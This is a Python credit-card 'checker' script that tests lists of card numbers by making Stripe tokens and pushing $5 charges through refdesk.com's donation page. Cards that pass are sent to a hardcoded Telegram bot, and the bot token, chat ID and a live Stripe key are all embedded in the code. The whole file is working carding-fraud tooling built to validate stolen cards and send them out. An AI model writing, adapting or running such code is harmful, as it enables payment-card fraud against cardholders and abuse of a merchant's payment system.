import requests
import os
import re
import time
import pyfiglet
import uuid
import random

# ANSI color codes
Z = '\033[1;31m'  # Red
F = '\033[2;32m'  # Green
B = '\033[2;36m'  # Cyan
X = '\033[1;33m'  # Yellow
C = '\033[2;35m'  # Purple

# Display banner
berlin_banner = pyfiglet.figlet_format("BERLIN", font="slant")
print(F + berlin_banner)
print(B + "=" * 50)
print(X + "Credit Card Checker - Stripe Token + Refdesk")
print(B + "=" * 50 + "\n")

# Telegram integration settings
TELEGRAM_BOT_TOKEN = "7937770611:AAFU2ydUMLDdVp2ThrXHSArudyZdGR1w4cc"
TELEGRAM_CHAT_ID = "553320839"

# Stripe API Key (Live Mode from the cURL)
STRIPE_PUBLIC_KEY = "pk_live_neDEP0XtKxt9WA2Ni49x6qn9"

# Function to send message to Telegram
def send_to_telegram(message):
    try:
        url = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
        data = {
            "chat_id": TELEGRAM_CHAT_ID,
            "text": message,
            "parse_mode": "HTML"
        }
        requests.post(url, data=data)
    except Exception:
        pass

# Generate random device/session IDs
def generate_uuid():
    return str(uuid.uuid4())

def generate_device_id():
    return generate_uuid()[:36]

def generate_muid():
    return generate_uuid()[:36] + "fc0171"

def generate_sid():
    return generate_uuid()[:36] + "0da8fa"

def generate_guid():
    return generate_uuid()[:36] + "bb686c"

def generate_email():
    random_hash = generate_uuid()[:8]
    return f"sayed{random_hash}@gmail.com"

# Open and read the combo file
combo = 'c.txt'
file = open(f'{combo}', "+r")
start_num = 0

# Process each line in the file
for P in file.readlines():
    try:
        start_num += 1
        cc = P.split("|")[0]
        mes = P.split("|")[1]
        ano = P.split("|")[2][-2:]
        cvv = P.split("|")[3].replace('\n', '')
        P = P.replace('\n', '')
        
        # Format month with leading zero if needed
        if len(mes) == 1:
            me = '0' + mes
        else:
            me = mes
        
        # Generate unique IDs for each attempt
        device_id = generate_device_id()
        muid = generate_muid()
        sid = generate_sid()
        guid = generate_guid()
        email = generate_email()
        current_time = int(time.time())
        
        # Headers for Stripe token creation
        token_headers = {
            'accept': 'application/json',
            'accept-language': 'ar',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': 'https://checkout.stripe.com',
            'priority': 'u=1, i',
            'referer': 'https://checkout.stripe.com/',
            'sec-ch-ua': '"Chromium";v="148", "Google Chrome";v="148", "Not/A)Brand";v="99"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
            'sec-fetch-dest': 'empty',
            'sec-fetch-mode': 'cors',
            'sec-fetch-site': 'same-site',
            'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36',
        }

        # Data for Stripe token creation
        token_data = f'email={email}&device_id={device_id}&time_checkout_opened={current_time}&time_checkout_loaded={current_time-6}&card[number]={cc}&card[cvc]={cvv}&card[exp_month]={me}&card[exp_year]={ano}&card[name]={email}&card[address_zip]=10001&time_on_page=20353&guid={guid}&muid={muid}&sid={sid}&key={STRIPE_PUBLIC_KEY}'

        try:
            # Step 1: Create Stripe token
            response = requests.post('https://api.stripe.com/v1/tokens', headers=token_headers, data=token_data)
            response_json = response.json()
            
            # Check for errors in the token creation response
            if 'error' in response_json:
                error_message = response_json['error'].get('message', 'Unknown error')
                print(Z+f'[{start_num}]',P,f'DECLINED - {error_message}')
                continue
                
            token_id = response_json.get('id')
            if not token_id:
                print(Z+f'[{start_num}]',P,'DECLINED - Failed to create token')
                continue
                
            print(F+f'[{start_num}] Token created: {token_id}')

            # Headers for charge request
            charge_headers = {
                'Accept': '*/*',
                'Accept-Language': 'ar,en-US;q=0.9,en;q=0.8,ro;q=0.7',
                'Connection': 'keep-alive',
                'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
                'Origin': 'https://secure.refdesk.com',
                'Referer': 'https://secure.refdesk.com/contribute/',
                'Sec-Fetch-Dest': 'empty',
                'Sec-Fetch-Mode': 'cors',
                'Sec-Fetch-Site': 'same-origin',
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Safari/537.36',
                'X-Requested-With': 'XMLHttpRequest',
                'sec-ch-ua': '"Chromium";v="148", "Google Chrome";v="148", "Not/A)Brand";v="99"',
                'sec-ch-ua-mobile': '?0',
                'sec-ch-ua-platform': '"Windows"',
            }

            # Data for charge request - amount 500 = $5
            charge_data = {
                'stripeToken': token_id,
                'stripeEmail': email,
                'amount': '500',
                'membership': '0',
                'first_name': '',
                'last_name': '',
                'password': '',
            }

            # Step 2: Process the payment
            charge_response = requests.post('https://secure.refdesk.com/contribute/charge.php', headers=charge_headers, data=charge_data)
            
            # Check response text for success/decline
            response_text = charge_response.text.lower()
            
            # Success indicators
            success_indicators = [
                "thank you",
                "success",
                "approved",
                "confirmation",
                "receipt"
            ]
            
            # Decline indicators
            decline_indicators = [
                "declined",
                "insufficient funds",
                "card does not support",
                "invalid",
                "expired",
                "incorrect"
            ]
            
            is_success = any(indicator in response_text for indicator in success_indicators)
            is_decline = any(indicator in response_text for indicator in decline_indicators)
            
            if is_success and not is_decline:
                print(F+f'[{start_num}]',P,'APPROVED ✅ - Payment successful!')
                
                # Send approved card to Telegram
                card_info = f"✅ <b>APPROVED CARD</b> ✅\n\n" \
                           f"<b>Card:</b> {cc}|{me}|{ano}|{cvv}\n" \
                           f"<b>Amount:</b> $5\n" \
                           f"<b>Status:</b> APPROVED\n" \
                           f"<b>Gateway:</b> Refdesk (Stripe)\n" \
                           f"<b>Token:</b> {token_id}"
                
                send_to_telegram(card_info)
            elif is_decline:
                print(Z+f'[{start_num}]',P,'DECLINED - Card declined')
            else:
                # Unknown response - show part of it for debugging
                print(X+f'[{start_num}]',P,f'UNKNOWN - Response: {charge_response.text[:100]}')
                
        except Exception as e:
            print(f"{Z}[{start_num}] Error processing {P}: {str(e)[:100]}")
            
    except Exception as e:
        print(f"{Z}[{start_num}] Error reading line: {str(e)[:50]}")

print(B + "\n" + "=" * 50)
print(X + "Checking completed!")
print(B + "=" * 50)